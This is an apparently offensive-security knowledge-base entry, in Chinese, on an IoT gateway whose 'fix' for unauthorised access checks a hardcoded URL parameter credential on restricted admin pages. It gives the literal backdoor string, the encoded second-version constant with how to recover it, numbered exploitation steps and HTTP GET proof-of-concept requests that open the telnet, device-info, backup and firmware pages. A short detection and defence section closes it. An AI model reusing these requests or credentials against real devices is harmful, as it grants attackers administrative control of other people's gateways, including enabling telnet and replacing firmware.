---
id: iot-gateway-restricted-page-query-param-hardcoded-backdoor-account
title: 网关「修复未授权」带出的硬编码后门账号：受限页面（telnet/backup/固件升级等）用 strstr 校验 URL 中的 username=root&password=!@qw34er，口令写死固件；二版改 MD5+base64 编码串 strcmp 仍可还原
type: scenario
domain: iot
path: iot
technique: gateway-restricted-page-hardcoded-query-param-backdoor-credential
tags:
- iot
- gateway
- backdoor
- hardcoded-credential
- authentication
- boa
- firmware
- strstr
severity: high
confidence: high
status: verified
created: '2026-12-20'
updated: '2026-12-20'
verification:
  verified_by: verifier-V1443
  verified_at: '2026-12-20T22:29:36+08:00'
  notes: 已对照原文与图片07-10/13核对：受限页面 strstr 校验 username=root&password=!@qw34er（图08），附参数即可打开 gui_device_info.html/telnet.html（图09/10）；受限页面清单与图07一致；二版 calPasswdMD5+strcmp 硬编码串经图13放大核对已修正前缀为 $1$（即 $1$j8mg2ejzef.FNAz2CnkUaaca，原草稿误读为两个感叹号加美元号）。
url: /docs/iot/iot-gateway-restricted-page-query-param-hardcoded-backdoor-account/
draft: false
kb_aliases:
- 网关硬编码后门账号
- username=root&password 查询参数后门
- 受限页面 URL 参数口令
- strstr username=root&password
- 固件硬编码账号密码后门
- calPasswdMD5 编码后门
- URL 参数型后门账号
---

## 一句话结论

某网关厂商修复「敏感页面未授权访问」时没有改成登录会话鉴权，而是在 BOA 里对 `/gui_device_info.html`、`/telnet.html`、`/backup.html`、`/logset.html`、`/update.html`、`/firm_upgrade.html`、`/certificate.html`、`/gui_restore_factory.html`、`/gui_test_reset.html` 等受限页面加了一道「URL 参数账号密码」检查：`strstr(url, "username=root&password=!@qw34er")` 命中即放行——口令硬编码在固件里、游客与管理员共用；在受限页面 URL 后直接附上 `?username=root&password=!@qw34er` 即可打开原「未授权」页面（查询设备信息、telnet 设置等）。二版修订把明文改成编码比较（`calPasswdMD5` 计算后与硬编码串 `$1$j8mg2ejzef.FNAz2CnkUaaca` 做 `strcmp`），但硬编码常量仍在固件中，还原明文口令后复用。

## 原理

- **修复背景**：上一版这些受限页面没有任何访问控制（未授权访问）；修复后 BOA 对受限页面的请求检查 URL 是否包含硬编码子串 `username=root&password=!@qw34er`（IDA `loc_1A05C`：`LDR R3, =(aUsernameRootPa …)` → `strstr` → 非零即放行）。
- **为什么是后门**：账号密码不是用户设置的登录态，而是写死在固件里的常量；任何能从固件/反汇编读到该串的人，把它作为查询参数带到页面 URL 即通过校验。原文指出游客与管理员访问这些受限页面时都会先判断这个账号密码。
- **受限页面清单（.rodata 字符串）**：`/gui_device_info.html`、`/gui_restore_factory.html`、`/gui_test_reset.html`、`/backup.html`、`/logset.html`、`/telnet.html`、`/update.html`、`/firm_upgrade.html`、`/certificate.html`。
- **二版修订（编码后门）**：明文比较改为 `calPasswdMD5`（MD5+base64 混合的自定义编码）后与硬编码串 `"$1$j8mg2ejzef.FNAz2CnkUaaca"` 做 `strcmp`；硬编码常量没有消失，只是被编码，攻击者离线分析编码/还原明文后仍可用 `username=root&password=<明文>` 访问受限页面。
- **风险面**：telnet 页（开启 telnet）、backup（下载配置）、firm_upgrade / update（上传固件）、certificate、restore_factory / test_reset 等全是高权限管理功能。

## 触发条件

- 固件属于含「硬编码查询参数口令」校验的版本。
- 受限页面路径已知（从 .rodata 或前端页面链接可得）。
- 明文版：直接 `?username=root&password=!@qw34er`；编码版：解出编码对应明文（或复现 `calPasswdMD5`）。

## 利用步骤

1. 在固件/BOA 反汇编中搜 `username=`、`password=` 字符串，或在 .rodata 中看到受限页面路径列表；定位 `strstr(..., "username=root&password=!@qw34er")` 的判断逻辑。
2. 访问任意受限页面并在 URL 后附 `?username=root&password=!@qw34er`，如 `http://192.168.1.1/telnet.html?username=root&password=!@qw34er` 或 `/gui_device_info.html?username=root&password=!@qw34er`。
3. 页面正常返回（telnet 设置页、设备信息页），说明校验被绕过。
4. 在 telnet.html 勾选并确定开启 telnet，登录设备；backup.html 可下载配置等。
5. 若固件已改为编码比较（`calPasswdMD5` + `strcmp` 硬编码串 `$1$j8mg2ejzef.FNAz2CnkUaaca`），离线逆出编码/明文口令后继续用明文参数访问。

## PoC

```http
GET /telnet.html?username=root&password=!@qw34er HTTP/1.1
Host: 192.168.1.1

GET /gui_device_info.html?username=root&password=!@qw34er HTTP/1.1
Host: 192.168.1.1
→ 返回受限页面（设备信息页显示设备型号/软件版本等、telnet 设置页可开启 telnet）
```

## 变体与关联

- 同一设备上的漏洞与修复事故：[[iot-gateway-boa-web-ping-exe-cgi-diag-ping-command-injection]]、[[iot-gateway-diag-cmd-injection-fix-bypass-separator-backtick-cmdsub]]。
- 同族 IoT 硬编码后门 / 默认凭据：[[iot-belkin-surf-firmware-hardcoded-backdoor-accounts-login-cgi]]、[[iot-alcatel-lucent-i240wq-gpon-ote-http-telnet-backdoor-hardcoded-cred]]、[[iot-dlink-nas-sharing-cgi-messagebus-backdoor-base64-system-rce]]、[[iot-tplink-wr740-httpdebug-backdoor-pty-cmd]]、[[iot-iptime-ax2004m-dcgi-debug-backdoor-command-injection]]。
- 变体：口令可能放在 Cookie/Header 而非查询参数；编码可能换成 base64/哈希等，只要等价明文可复现即可复用。
- 边界：校验若改成真正的会话鉴权（登录态 token）则不可用；编码版需要逆向编码函数或拿到明文。

## 检测与防御

- 检测：访问受限页面（telnet.html、backup.html、firm_upgrade.html 等）的 URL 带 `username=`/`password=` 查询参数；固件二进制含 `strstr(..., "username=")` 或疑似硬编码口令串（如 `!@qw34er`、编码串 `$1$j8…`）；异常来源直接访问管理页面。
- 防御：移除硬编码口令；受限页面接入真正的登录会话与角色鉴权（会话 token、CSRF 防护）；固件发布前做静态泄漏扫描，禁止把任何凭据常量写进固件；找回/出厂功能不要回显密码。
